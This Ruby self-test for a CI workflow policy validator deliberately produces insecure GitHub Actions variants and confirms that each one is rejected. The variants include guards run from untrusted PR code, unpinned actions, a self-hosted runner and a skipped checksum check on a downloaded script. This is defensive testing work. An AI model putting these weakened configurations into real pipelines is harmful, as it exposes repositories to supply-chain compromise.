        ["prose guard that passes an offender", prose_offender, prose_offender.sub("exit 1", "exit 0"), PROSE_GUARD_STEP],
        ["prose guard printing PR file names unfenced", %Q{          echo "::stop-commands::${stop}"\n}, "", PROSE_GUARD_STEP],
        ["prose-size-check creating its check under another name", "-f name=prose-size-check ", "-f name=prose ", "Start check on the exact PR head"],
        ["prose-size-check under a paths filter", /^    types: \[.*\]\n/, ->(match) { "#{match[0]}    paths: ['claude/**']\n" }, nil],
        ["prose-size-check with the bare same-repository guard", /^    if: .*\n/, "    if: #{SAME_REPO_GUARD}\n", nil],
        ["prose-size-check on a self-hosted runner", "runs-on: ubuntu-latest", "runs-on: [self-hosted, macOS, ARM64]", nil]
      ].each { |label, from, to, step| hostile.call(label, prose, prose_original, from, to, step: step) }
      File.write(prose, prose_original)

      # The guard step RUNS as frozen: its own constant under bash as Actions
      # runs it, the trusted guard beside this validator measuring a scratch
      # Hatsu-shaped tree built from that guard's own diet list and ceiling,
      # never the pull request's tree. Within every ceiling it passes; a
      # dieted skill one byte over fails the step, its offender named inside
      # the fence (the row's own format is prose-guard's fixture's to hold); a
      # failing description parser names the unmeasurable skill inside the
      # fence; a token that is not fresh fails before anything is measured; a root that
      # is no Hatsu checkout fails as wiring. Without the guard or its tools
      # these cases cannot run, a failure here, never a skip.
      guard_script = File.join(__dir__, "prose_size_check.sh")
      fail_policy("self-test: #{PROSE_WORKFLOW} runs scripts/prose_size_check.sh, which is not beside this validator") unless File.file?(guard_script)
      %w[bash sh perl openssl awk node].each do |tool|
        found = ENV.fetch("PATH", "").split(File::PATH_SEPARATOR).any? { |dir| File.executable?(File.join(dir, tool)) }
        fail_policy("self-test: the prose guard step's runtime cases need #{tool} on PATH") unless found
      end
      guard_text = File.read(guard_script)
      dieted = guard_text[/^DIETED_SKILLS="([^"]*)"/m, 1].to_s.split
      skill_max = guard_text[/^SKILL_MAX=(\d+)$/, 1].to_i
      fail_policy("self-test: could not read DIETED_SKILLS and SKILL_MAX from scripts/prose_size_check.sh") if dieted.empty? || skill_max.zero?
      Dir.mktmpdir("hatsu-prose-guard") do |dir|
        FileUtils.mkdir_p(File.join(dir, ".trusted/scripts"))
        FileUtils.cp(guard_script, File.join(dir, ".trusted/scripts/prose_size_check.sh"))
        %w[prose_desc.awk prose_headroom_warn.ts].each do |name|
          companion = File.join(__dir__, name)
          fail_policy("self-test: #{name} is not beside the prose guard") unless File.file?(companion)
          FileUtils.cp(companion, File.join(dir, ".trusted/scripts", name))
        end
        FileUtils.mkdir_p(File.join(dir, "claude/agents"))
        agent = File.join(dir, "claude/agents/scout.md")
        File.write(agent, "a scratch agent\n")
        dieted.each do |skill|
          FileUtils.mkdir_p(File.join(dir, "claude/skills", skill))
          File.write(File.join(dir, "claude/skills", skill, "SKILL.md"), "a scratch skill\n")
        end
        skill_relative = "claude/skills/#{dieted.first}/SKILL.md"
        skill = File.join(dir, skill_relative)
        skill_text = "---\nname: #{dieted.first}\ndescription: A scratch skill.\n---\n"
        File.write(skill, skill_text)
        parser = File.join(dir, ".trusted/scripts/prose_desc.awk")
        fence = /^::stop-commands::(stop_[0-9a-f]{32})\n.*^::\1::$/m
        stand_in = lambda do |name, body|
          bin = File.join(dir, name)
          FileUtils.mkdir_p(bin)
          File.write(File.join(bin, "openssl"), body)
          File.chmod(0o755, File.join(bin, "openssl"))
          bin
        end
        failing = stand_in.call("openssl-fails", "#!/bin/sh\nexit 1\n")
        silent = stand_in.call("openssl-silent", "#!/bin/sh\nexit 0\n")
        # [label, arrange, a PATH entry first, exit, texts, the fenced text -- nil where no fence may print]
        [
          ["every file within its ceiling", -> {}, nil, 0, ["prose ok", "every measured file is within its prose ceiling."], ""],
          ["a dieted skill one byte over", -> { File.write(skill, "x" * (skill_max + 1)) }, nil, 1,
           ["::error::a file is over its prose ceiling"], skill_relative],
          ["an openssl that fails", -> { File.write(skill, skill_text) }, failing, 1, ["::error::could not draw a fresh token"], nil],
          ["an openssl that prints nothing", -> {}, silent, 1, ["::error::could not draw a fresh token"], nil],
          ["a readable description parser that exits nonzero", -> { File.write(parser, "BEGIN { exit 7 }\n") }, nil, 1,
           ["::error::a file is over its prose ceiling, or could not be measured"],
           "UNMEASURABLE  #{skill_relative} -- the description could not be measured"],
          ["a root that is no Hatsu checkout", -> { FileUtils.mv(File.join(dir, "claude/skills"), File.join(dir, "skills-moved")) }, nil, 1,
           ["::error::the prose guard could not run (exit 2), a wiring refusal"], ""]
        ].each do |label, arrange, path_first, want_status, want_text, fenced|
          arrange.call
          path = [path_first, ENV.fetch("PATH")].compact.join(File::PATH_SEPARATOR)
          out, status = Open3.capture2e({ "PATH" => path }, "bash", "--noprofile", "--norc", "-eo", "pipefail",
                                        "-c", PROSE_FROZEN_GUARD.fetch("run"), chdir: dir, unsetenv_others: true)
          fence_ok = if fenced.nil?
                       !out.include?("::stop-commands::")
                     else
                       (match = out.match(fence)) && match[0].include?(fenced)
                     end
          ok = status.exitstatus == want_status && want_text.all? { |text| out.include?(text) } && fence_ok
          fail_policy("self-test: #{PROSE_GUARD_STEP.inspect} with #{label} exited #{status.exitstatus}, printing #{out.strip.inspect}") unless ok
        end
      end
      prose_installed ? File.write(prose, prose_original) : FileUtils.rm(prose)
      validate_repo(tmp, announce: false)
    end

    # --- prose-ambiguity-check.yml (HR-13) -------------------------------------
    # Installed by its step two, and required to be: its absence is refused, as
    # prose-size-check.yml's is, so a checkout without it never reaches these cases
    # (the first validate_repo(tmp) above refused it for the missing file already).
    # Step one judged the staged copy at templates/ as if installed; that copy left
    # with the landing, so the installed file is the one judged here. Guarded by its
    # own File.file? only, beside the prose-size block, not inside it.
    canon = File.join(tmp, ".github/workflows", CANON_LINT_WORKFLOW)
    if File.file?(canon)
      canon_original = File.read(canon)
      validate_repo(tmp, announce: false)
      FileUtils.rm(canon)
      expect_rejected("#{CANON_LINT_WORKFLOW} missing") { validate_repo(tmp) }
      # Derive both controls from frozen step maps, never from the installed
      # implementation: main's trusted checker must self-test the future Nen
      # workflow just as it self-tests today's Node workflow.
      start_at = canon_original.index("      - name: #{EXPECTED_STEPS.fetch(CANON_LINT_WORKFLOW)[1]}\n")
      finish_at = canon_original.index("      - name: #{EXPECTED_STEPS.fetch(CANON_LINT_WORKFLOW).last}\n")
      fail_policy("self-test: missing canon lint fixture boundaries") unless start_at && finish_at
      canon_with = lambda do |steps|
        canon_original[0...start_at] + steps.map { |name, frozen| render_step(name, frozen) + "\n" }.join + canon_original[finish_at..-1]
      end
      canon_node = canon_with.call({
        "Checkout PR head (data only — nothing from here is executed)" => READINESS_FROZEN_HEAD_CHECKOUT,
        "Checkout guard code from the trusted workflow revision" => READINESS_FROZEN_TRUSTED_CHECKOUT,
        CANON_LINT_NODE_STEP => CANON_LINT_FROZEN_NODE,
        "Enforce workflow runner policy from trusted workflow revision" => READINESS_FROZEN_POLICY,
        CANON_LINT_STEP => CANON_LINT_FROZEN_GUARD
      })
      canon_nen = canon_with.call(CANON_LINT_NEN_FROZEN_STEPS)
      File.write(canon, canon_node)
      validate_repo(tmp, announce: false)
      canon_offender = %Q{the baseline never grows (HR-13)."\n              exit 1\n}
      [
        ["canon lint run from the PR checkout", "guard=.trusted/scripts/prose_ambiguity_check.mts", "guard=scripts/prose_ambiguity_check.mts", CANON_LINT_STEP],
        ["canon lint reading the PR's own rules", "rules=.trusted/contracts/prose.lint.json", "rules=contracts/prose.lint.json", CANON_LINT_STEP],
        ["canon lint without the base baseline", %Q{ --base-baseline "$PWD/$base"}, "", CANON_LINT_STEP],
        ["canon lint growing against the PR's own baseline", "base=.trusted/contracts/prose.lint.baseline.json", "base=contracts/prose.lint.baseline.json", CANON_LINT_STEP],
        ["canon lint on an unpinned node", "node-version: 24", "node-version: latest", CANON_LINT_NODE_STEP],
        ["canon lint's setup-node on a floating tag", "uses: actions/setup-node@949feb2413d6458794dcd2491c4babbbce0c15c1", "uses: actions/setup-node@v7", CANON_LINT_NODE_STEP],
        ["canon lint that passes a finding", canon_offender, canon_offender.sub("exit 1", "exit 0"), CANON_LINT_STEP],
        ["canon lint printing PR file names unfenced", %Q{          echo "::stop-commands::${stop}"\n}, "", CANON_LINT_STEP],
        ["canon-lint creating its check under another name", "-f name=canon-lint ", "-f name=lint ", "Start check on the exact PR head"]
      ].each { |label, from, to, step| hostile.call(label, canon, canon_node, from, to, step: step) }
      # The next form must pass before installation; mixing forms or changing
      # any frozen body (a third form) must fail main's trusted policy.
      File.write(canon, canon_nen)
      validate_repo(tmp, announce: false)
      [
        ["Nen lint with the PR's own rules", "rules=.trusted/contracts/prose.lint.json", "rules=contracts/prose.lint.json", CANON_LINT_STEP],
        ["Nen lint without base baseline", ' --base-baseline "$PWD/$base"', "", CANON_LINT_STEP],
        ["Nen lint without explicit baseline", ' --baseline contracts/prose.lint.baseline.json', "", CANON_LINT_STEP],
        ["Nen lint without skill paths", " --skill-paths 'claude/skills/*/SKILL.md,claude/agents/*.md,claude/rules/*.md'", "", CANON_LINT_STEP],
        ["Nen lint with a checkout binary", '"$NEN_BIN" canon lint', './nen canon lint', CANON_LINT_STEP],
        ["Nen lint unfenced", %Q{          echo "::stop-commands::${stop}"\n}, "", CANON_LINT_STEP],
        ["Nen lint accepting findings", canon_offender, canon_offender.sub("exit 1", "exit 0"), CANON_LINT_STEP],
        ["Nen lint with an untrusted pin", ".trusted/nen/contract.json", "nen/contract.json", TRUSTED_PIN_STEP],
        ["Nen lint running before digest", %Q{          echo "bin=$bin" >> "$GITHUB_OUTPUT"\n}, %Q{          echo "bin=$bin" >> "$GITHUB_OUTPUT"\n          "$bin" --version\n}, "Bootstrap nen at the trusted pinned ref (checksum-verified, two steps, never a pipe)"],
        ["Nen lint without script verification", %Q{          printf '%s  %s\\n' "$SCRIPT_SHA256" "${RUNNER_TEMP}/nen-bootstrap.sh" | sha256sum -c -\n}, "", "Bootstrap nen at the trusted pinned ref (checksum-verified, two steps, never a pipe)"],
        ["Nen lint with a third body", '"$NEN_BIN" canon lint', '"$NEN_BIN" canon lint --json', CANON_LINT_STEP],
        ["Nen lint hashing the wrong binary", 'sha256sum "$NEN_BIN"', 'sha256sum "$0"', NEN_DIGEST_STEP],
        ["Nen lint without the pin step", render_step(TRUSTED_PIN_STEP, CANON_LINT_NEN_PIN) + "\n", "", TRUSTED_PIN_STEP],
        ["Nen lint without bootstrap", render_step("Bootstrap nen at the trusted pinned ref (checksum-verified, two steps, never a pipe)", CANON_LINT_NEN_BOOTSTRAP) + "\n", "", "Bootstrap nen at the trusted pinned ref (checksum-verified, two steps, never a pipe)"],
        ["Nen lint missing digest", render_step(NEN_DIGEST_STEP, NEN_DIGEST_FROZEN) + "\n", "", NEN_DIGEST_STEP],
        ["Nen lint carrying Node too", "      - name: #{CANON_LINT_STEP}\n", render_step(CANON_LINT_NODE_STEP, CANON_LINT_FROZEN_NODE) + "\n      - name: #{CANON_LINT_STEP}\n", CANON_LINT_NODE_STEP]
      ].each { |label, from, to, step| hostile.call(label, canon, canon_nen, from, to, step: step) }
      CANON_LINT_NEN_FROZEN_STEPS.each do |name, frozen|
        hostile.call("Nen lint changed frozen #{name}", canon, canon_nen,
                     render_step(name, frozen), render_step(name, frozen.merge("continue-on-error" => "true")), step: name)
      end
      File.write(canon, canon_original)
      # A synthetic download proves the trust boundary executes in the right
      # order: mismatched script bytes never reach bash, and even the matching
      # script only prints a binary path (the independent digest runs later).
      Dir.mktmpdir("hatsu-canon-bootstrap") do |dir|
        FileUtils.mkdir_p(File.join(dir, ".trusted/nen"))
        contract = File.join(dir, ".trusted/nen/contract.json")
        payload = File.join(dir, "payload.sh")
        marker = File.join(dir, "bootstrap-ran")
        binary_marker = File.join(dir, "binary-ran")
        binary = File.join(dir, "nen")
        File.write(binary, "#!/bin/sh\ntouch \"#{binary_marker}\"\n")
        File.chmod(0o755, binary)
        File.write(payload, "#!/bin/sh\ntouch \"#{marker}\"\nprintf '%s\\n' \"#{binary}\"\n")
        script_sha = Digest::SHA256.file(payload).hexdigest
        stubs = File.join(dir, "stubs")
        FileUtils.mkdir_p(stubs)
        File.write(File.join(stubs, "curl"), "#!/bin/sh\ncp \"$FIXTURE_DOWNLOAD\" \"$4\"\n")
        File.chmod(0o755, File.join(stubs, "curl"))
        output = File.join(dir, "output")
        [script_sha, nil, "#{script_sha}\n"].each do |digest|
          File.write(contract, JSON.generate("dependency" => { "pinned_ref" => "v0.28.0", "bootstrap" => { "scriptSha256" => digest } }))
          File.write(output, "")
          out, status = Open3.capture2e({ "PATH" => ENV.fetch("PATH"), "GITHUB_OUTPUT" => output },
                                       "bash", "--noprofile", "--norc", "-c", CANON_LINT_NEN_PIN.fetch("run"),
                                       chdir: dir, unsetenv_others: true)
          ok = digest == script_sha ? status.success? && File.read(output).include?("script_sha=#{script_sha}\n") : !status.success?
          fail_policy("self-test: canon bootstrap pin accepted a missing/malformed digest or refused its control: #{out}") unless ok
        end
        [false, true].each do |altered|
          File.write(payload, File.read(payload) + "# altered download\n") if altered
          FileUtils.rm_f(marker)
          FileUtils.rm_f(binary_marker)
          File.write(output, "")
          env = { "PATH" => [stubs, ENV.fetch("PATH")].join(File::PATH_SEPARATOR),
                  "PINNED_REF" => "v0.28.0", "SCRIPT_SHA256" => script_sha,
                  "RUNNER_TEMP" => dir, "GITHUB_OUTPUT" => output, "FIXTURE_DOWNLOAD" => payload }
          out, status = Open3.capture2e(env, "bash", "--noprofile", "--norc", "-c",
                                       CANON_LINT_NEN_BOOTSTRAP.fetch("run"), chdir: dir, unsetenv_others: true)
          ok = if altered
                 !status.success? && !File.exist?(marker) && File.read(output).empty?
               else
                 status.success? && File.exist?(marker) && File.read(output).include?("bin=#{binary}\n")
               end
          fail_policy("self-test: canon bootstrap script integrity/order failed (altered=#{altered}): #{out}") unless ok && !File.exist?(binary_marker)
        end
      end
      # Exercise the actual trusted-CI entrypoint, including every fixture,
      # against both installed forms. Children skip only this recursive driver;
      # all self-test assertions and the final validate_repo still run there.
      unless ENV["HATSU_POLICY_CANON_ENTRYPOINT_CHILD"] == "1"
        { "Node" => canon_node, "Nen" => canon_nen }.each do |label, workflow|
          Dir.mktmpdir("hatsu-canon-entrypoint") do |entry_root|
            FileUtils.mkdir_p(File.join(entry_root, ".github/workflows"))
            Dir.glob(File.join(root, ".github/workflows/*.{yml,yaml}")).each do |path|
              FileUtils.cp(path, File.join(entry_root, ".github/workflows"))
            end
            FileUtils.cp_r(File.join(root, "templates"), entry_root)
            FileUtils.mkdir_p(File.join(entry_root, "scripts"))
            FileUtils.cp(File.join(root, "scripts/readiness_ci_verdict.mts"), File.join(entry_root, "scripts"))
            File.write(File.join(entry_root, ".github/workflows", installed_names.fetch(CANON_LINT_WORKFLOW)), workflow)
            if label == "Nen"
              PORTABLE_HOSTED_ALIASES.each do |replacement, original|
                next if installed_names.fetch(original) == replacement
                FileUtils.mv(File.join(entry_root, ".github/workflows", original), File.join(entry_root, ".github/workflows", replacement))
              end
            end
            sync_builder.call(File.join(entry_root, ".github/workflows"))
            out, status = Open3.capture2e({ "HATSU_POLICY_CANON_ENTRYPOINT_CHILD" => "1" },
                                         RbConfig.ruby, File.expand_path(__FILE__), "--self-test", entry_root)
            workflow_count = Dir.glob(File.join(entry_root, ".github/workflows/*.{yml,yaml}")).length
            unless status.success? && out.include?("negative fixtures passed") && out.include?("#{workflow_count} workflows structurally valid")
              fail_policy("self-test: full --self-test entrypoint with #{label} canon lint exited #{status.exitstatus}:\n#{out}")
            end
          end
        end
        Dir.mktmpdir("hatsu-non-cancelling-readiness-entrypoint") do |entry_root|
          FileUtils.mkdir_p(File.join(entry_root, ".github/workflows"))
          FileUtils.cp_r(File.join(root, "templates"), entry_root)
          Dir.glob(File.join(root, ".github/workflows/*.{yml,yaml}")).each do |path|
            FileUtils.cp(path, File.join(entry_root, ".github/workflows"))
          end
          FileUtils.mkdir_p(File.join(entry_root, "scripts"))
          FileUtils.cp(File.join(root, "scripts/readiness_ci_verdict.mts"), File.join(entry_root, "scripts"))
          File.write(File.join(entry_root, ".github/workflows", installed_names.fetch("pr-readiness.yml")), non_cancelling_frozen)
          out, status = Open3.capture2e({ "HATSU_POLICY_CANON_ENTRYPOINT_CHILD" => "1" },
                                       RbConfig.ruby, File.expand_path(__FILE__), "--self-test", entry_root)
          workflow_count = Dir.glob(File.join(entry_root, ".github/workflows/*.{yml,yaml}")).length
          unless status.success? && out.include?("negative fixtures passed") && out.include?("#{workflow_count} workflows structurally valid")
            fail_policy("self-test: full --self-test entrypoint with non-cancelling Hatsu readiness exited #{status.exitstatus}:\n#{out}")
          end
        end
        Dir.mktmpdir("hatsu-non-cancelling-consumer-readiness") do |consumer_root|
          FileUtils.mkdir_p(File.join(consumer_root, ".github/workflows"))
          Dir.glob(File.join(root, ".github/workflows/*.{yml,yaml}")).each do |path|
            FileUtils.cp(path, File.join(consumer_root, ".github/workflows"))
          end
          consumer_readiness = File.join(consumer_root, ".github/workflows", installed_names.fetch("pr-readiness.yml"))
          File.write(consumer_readiness, non_cancelling_rendered)
          validate_repo(consumer_root, announce: false)
          validate_workflow(consumer_readiness, hatsu: false, require_non_cancelling_readiness: true)
        end
        puts "workflow-runner-policy: full --self-test entrypoints passed for Node, Nen canon lint, and non-cancelling readiness"
      end
    end

    # Remove the builder again: the ABSENT case must still validate after all
    # of this file's churn, confirming its optionality one more time.
    FileUtils.rm(regenerate)
    validate_repo(tmp, announce: false)

    # And the control: a DIAGNOSTIC naming the file is not a read. This workflow
    # already carries `echo "::error::nen/contract.json carries no ..."`, mid-line
    # inside a `|| { ... }` guard, and it must keep validating.
    File.write(surface, surface_original)
    validate_repo(tmp, announce: false)
  end
  puts "workflow-runner-policy: negative fixtures passed"
end

root = File.expand_path(ARGV.last && ARGV.last != "--self-test" ? ARGV.last : File.join(__dir__, ".."))
self_test(root) if ARGV.include?("--self-test")
validate_repo(root)
